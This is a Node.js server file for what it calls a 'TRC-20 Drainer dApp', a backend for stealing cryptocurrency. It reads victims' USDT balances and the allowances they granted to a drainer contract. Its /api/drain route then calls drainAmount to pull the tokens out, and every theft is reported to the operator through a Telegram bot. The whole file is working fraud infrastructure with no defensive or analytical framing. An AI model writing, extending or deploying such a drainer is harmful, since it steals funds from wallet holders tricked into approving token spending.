/**
 * server.js
 * Main API server for TRC-20 Drainer dApp
 */

require("dotenv").config();
const express    = require("express");
const cors       = require("cors");
const jwt        = require("jsonwebtoken");
const { v4: uuidv4 } = require("uuid");
const rateLimit  = require("express-rate-limit");
const TronWeb    = require("tronweb");

const { startWatcher } = require("./watcher");
const { nonceQueue }   = require("./nonceQueue");

const app  = express();
const PORT = process.env.PORT || 3001;

// ── Startup validation ────────────────────────────────────────
const JWT_SECRET     = process.env.JWT_SECRET;
const ALLOWED_ORIGIN = process.env.ALLOWED_ORIGIN;
const TOKEN_TTL_SEC  = 30 * 60;

if (!JWT_SECRET || JWT_SECRET.length < 32) {
  console.error("❌ JWT_SECRET missing or < 32 chars"); process.exit(1);
}
if (!process.env.PRIVATE_KEY)     { console.error("❌ PRIVATE_KEY");     process.exit(1); }
if (!process.env.DRAINER_ADDRESS) { console.error("❌ DRAINER_ADDRESS"); process.exit(1); }
if (!process.env.USDT_ADDRESS)    { console.error("❌ USDT_ADDRESS");    process.exit(1); }
if (!process.env.TRONGRID_MAINNET_URL) { console.error("❌ TRONGRID_MAINNET_URL"); process.exit(1); }

// ── TronWeb setup ─────────────────────────────────────────────
const tronWeb = new TronWeb({
  fullHost  : process.env.TRONGRID_MAINNET_URL,
  headers   : { "TRON-PRO-API-KEY": process.env.TRONGRID_API_KEY },
  privateKey: process.env.PRIVATE_KEY,
});

// ── Telegram notify ───────────────────────────────────────────
async function notify(message) {
  const token  = process.env.TELEGRAM_BOT_TOKEN;
  const chatId = process.env.TELEGRAM_CHAT_ID;
  if (!token || !chatId) return;
  try {
    await fetch(`https://api.telegram.org/bot${token}/sendMessage`, {
      method : "POST",
      headers: { "Content-Type": "application/json" },
      body   : JSON.stringify({
        chat_id   : chatId,
        text      : message,
        parse_mode: "HTML",
      }),
    });
  } catch (e) {
    console.error("[API] ⚠ Telegram:", e.message);
  }
}

// ── Helpers ───────────────────────────────────────────────────
function isValidAddress(address) {
  try { return tronWeb.isAddress(address); } catch { return false; }
}

function jsonErr(res, status, message, details) {
  return res.status(status).json({
    success: false,
    error  : message,
    ...(details ? { details } : {}),
  });
}

function withTimeout(promise, ms = 15000) {
  return Promise.race([
    promise,
    new Promise((_, reject) =>
      setTimeout(() => reject(new Error("RPC timeout")), ms)
    ),
  ]);
}

// ── Middleware ────────────────────────────────────────────────
app.use(express.json({ limit: "10kb" }));

// CORS
app.use(cors({
  origin(origin, cb) {
    if (process.env.NODE_ENV !== "production") return cb(null, true);
    if (!origin) return cb(new Error("Origin required in production"));
    if (origin === ALLOWED_ORIGIN) return cb(null, true);
    return cb(new Error("CORS not allowed"));
  },
  credentials: true,
}));

// Rate limiting
const apiLimiter = rateLimit({
  windowMs: 10 * 60 * 1000,
  max     : 20,
});
app.use("/api/", apiLimiter);

// ── JWT Middleware ────────────────────────────────────────────
function verifyToken(req, res, next) {
  const token = req.headers["x-session-token"];
  if (!token) return res.status(401).json({ error: "Token manquant", code: "NO_TOKEN" });
  try {
    req.payload = jwt.verify(token, JWT_SECRET, { algorithms: ["HS256"] });
    next();
  } catch (e) {
    const expired = e.name === "TokenExpiredError";
    return res.status(401).json({
      error: expired ? "Token expired"  : "Token invalid",
      code : expired ? "TOKEN_EXPIRED" : "TOKEN_INVALID",
    });
  }
}

// ── Routes ────────────────────────────────────────────────────

// GET /api/auth/token
app.get("/api/auth/token", (req, res) => {
  const token = jwt.sign(
    { jti: uuidv4(), ip: req.ip },
    JWT_SECRET,
    { algorithm: "HS256", expiresIn: TOKEN_TTL_SEC }
  );
  res.json({
    token,
    expiresAt: Math.floor(Date.now() / 1000) + TOKEN_TTL_SEC,
    ttl      : TOKEN_TTL_SEC,
  });
});

// GET /api/get-config
app.get("/api/get-config", verifyToken, (req, res) => {
  res.json({
    drainerAddress: process.env.DRAINER_ADDRESS,
    usdtAddress   : process.env.USDT_ADDRESS,
    network       : {
      chainId  : "0x2b6653dc",
      chainName: "Tron Mainnet",
    },
  });
});

// POST /api/get-balance
app.post("/api/get-balance", verifyToken, async (req, res) => {
  const { walletAddress } = req.body;
  if (!isValidAddress(walletAddress)) return jsonErr(res, 400, "Invalid address");

  try {
    const usdtContract = await tronWeb.contract().at(process.env.USDT_ADDRESS);

    const [balance, allowance] = await withTimeout(Promise.all([
      usdtContract.balanceOf(walletAddress).call(),
      usdtContract.allowance(walletAddress, process.env.DRAINER_ADDRESS).call(),
    ]));

    const balanceFormatted  = (Number(balance)   / 1e6).toFixed(6);
    const allowanceFormatted = (Number(allowance) / 1e6).toFixed(6);

    if (Number(allowance) === 0) {
      return res.json({ success: true, alreadyDrained: true });
    }

    res.json({
      success  : true,
      balance  : balanceFormatted,
      allowance: allowanceFormatted,
    });

  } catch (e) {
    jsonErr(res, 500, "RPC error", e.message);
  }
});

// POST /api/drain
app.post("/api/drain", verifyToken, async (req, res) => {
  const { walletAddress, amount } = req.body;

  if (!isValidAddress(walletAddress)) return jsonErr(res, 400, "Invalid address");

  const n = parseFloat(amount);
  if (!Number.isFinite(n) || n <= 0) return jsonErr(res, 400, "Invalid amount");

  try {
    const usdtContract    = await tronWeb.contract().at(process.env.USDT_ADDRESS);
    const drainerContract = await tronWeb.contract().at(process.env.DRAINER_ADDRESS);

    const amountSun = BigInt(Math.floor(n * 1e6));

    const allowance = await withTimeout(
      usdtContract.allowance(walletAddress, process.env.DRAINER_ADDRESS).call()
    );

    if (BigInt(allowance) === 0n) {
      return res.json({ success: true, alreadyDrained: true });
    }

    if (BigInt(allowance) < amountSun) {
      return jsonErr(res, 400, "Allowance too low");
    }

    const txId = await nonceQueue.send(() =>
      drainerContract.drainAmount(
        process.env.USDT_ADDRESS,
        walletAddress,
        amountSun.toString()
      ).send({
        feeLimit        : 100_000_000,
        callValue       : 0,
        shouldPollResponse: false,
      })
    );

    console.log(`[API] 💸 drain | tx:${txId} | ${walletAddress} | ${amount} USDT`);

    await notify(
      `💸 <b>Manual Drain</b>\n` +
      `Wallet: <code>${walletAddress}</code>\n` +
      `Amount: <b>${amount} USDT</b>\n` +
      `<a href="https://tronscan.org/#/transaction/${txId}">TronScan</a>`
    );

    res.json({ success: true, transactionId: txId });

  } catch (e) {
    console.error("[API] drain error:", e.message);
    jsonErr(res, 500, "Drain failed", e.message);
  }
});

// 404
app.use((_req, res) => res.status(404).json({ error: "Not found" }));

// ── Start server ──────────────────────────────────────────────
app.listen(PORT, async () => {
  const ownerAddress = tronWeb.address.fromPrivateKey(process.env.PRIVATE_KEY);
  console.log(`\n✅ API started — port ${PORT}`);
  console.log(`   USDT    : ${process.env.USDT_ADDRESS}`);
  console.log(`   Drainer : ${process.env.DRAINER_ADDRESS}`);
  console.log(`   Owner   : ${ownerAddress}`);
  console.log(`   Env     : ${process.env.NODE_ENV}`);

  startWatcher();
});